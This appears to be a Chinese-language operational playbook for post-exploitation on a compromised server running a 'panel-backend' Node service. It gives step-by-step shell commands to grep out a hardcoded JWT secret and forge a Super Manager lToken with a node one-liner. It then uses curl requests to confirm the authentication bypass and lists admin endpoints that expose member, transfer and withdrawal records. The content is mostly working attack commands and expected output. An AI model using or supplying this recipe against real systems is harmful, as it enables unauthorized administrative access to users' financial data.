# panel-backend 硬编码 JWT_SECRET → 伪造 Super Manager lToken
# 适用：已控主机（webshell/SSH/低权本地用户），能读 panel-backend 源码并访问本机后端端口

## 0. 前置确认
#    端口/进程：ss -ltnp | grep -E '3367|node'；ls /www/wwwroot/*/panel-backend
#    后台可能在 127.0.0.1:<port>（本例 3367），只监本机 → 需本地执行或隧道/SSRF

## 1. 取密钥（不要只认 config.js，几个常见落点一起 grep）
grep -rn "JWT_SECRET\|jwt_secret\|signSecret" /www/wwwroot/*/panel-backend/*.js \
     /www/wwwroot/*/panel-backend/**/*.js 2>/dev/null
# 典型回显（config.js，644 root:root）：
#   JWT_SECRET: process.env.JWT_SECRET || '<REDACTED-32位常量>'
# 取其中的兜底常量；若只给出 process.env.X，再查 .env / pm2 ecosystem 文件 / docker-compose。

## 2. 看中间件，确认判据字段（决定 payload 形状）
sed -n '1,80p' /www/wwwroot/*/panel-backend/middleware/auth.js
# 常见逻辑：jwt.verify(token, JWT_SECRET, {algorithms:['HS256']}) 后
#   if (p.type !== '<expected>') -> 拒绝；role 数值越大权限越高（本例 12 = Super Manager）
# token 类型三态：sToken（子账号）/lToken（登录态）/rToken（刷新），按被保护接口选

## 3. 自签（用项目自己的 node_modules，避免依赖缺失）
cd /www/wwwroot/<brand>/panel-backend
node -e '
const jwt=require("jsonwebtoken");
const SECRET=process.env.JWT_SECRET || "<REDACTED-32位常量>";
const p={shard:"b8",part:88,id:"smgr_central",role:12,path:"1",parent:null,nr:1,type:"lToken"};
console.log(jwt.sign(p,SECRET,{expiresIn:3600}));
' > /tmp/lt.jwt

## 4. 验证（必须做阴性对照）
# 4a. 无 token 基线：期望 {"Error":true,"Message":"error_not_logged_in"}
curl -s http://127.0.0.1:3367/api-admin/status | head -c 300; echo
# 4b. 携带伪造 token：期望不再是 not_logged_in（进入业务/DB 层即算通过验签）
curl -s -H "x-access-token: $(cat /tmp/lt.jwt)" http://127.0.0.1:3367/api-admin/status; echo
#     本例回显：HTTP 200 {"success":false,"error":"ERROR: relation \"api_clients\" does not exist ..."}
#     —— SQL 报错说明已过 jwt.verify + type 校验，鉴权被绕过（后端自身库缺表属旁支问题）
# 4c. 错密钥对照：用同族另一品牌常量签的 token 打同一接口，应仍为 error_not_logged_in

## 5. 拿到管理面后（只读优先，注意合规边界）
#   /api-admin/*（状态、配置、报表）、/ousr、/omng、partner/api、
#   members/transfers/reports —— 会员、划转、出金记录
#   本目标同类枚举结论：该后台中未存 NOWPayments 面板账号/密码、TOTP seed、
#   payout 白名单（另记 fact），即「后台管理面全读」≠「拿到支付通道出金能力」。

## 失败时的常见原因
# - error_not_logged_in：密钥不对（多品牌主机上每个品牌 config.js 不同，别串用）；
#   payload.type 不是该中间件期望的 sToken/lToken/rToken；
#   header 名不对（本例 x-access-token，也有 Authorization: Bearer 的部署）。
# - 401/403 且无 JSON：token 过期（expiresIn 过期）或 clock 偏差。
# - 连接失败：端口只监听 127.0.0.1 且你在远端 —— 需在主机上执行，或先做端口转发。
# - 签名算法：middleware 若写死 algorithms:['HS256']，不能用 none/RS256 混淆。
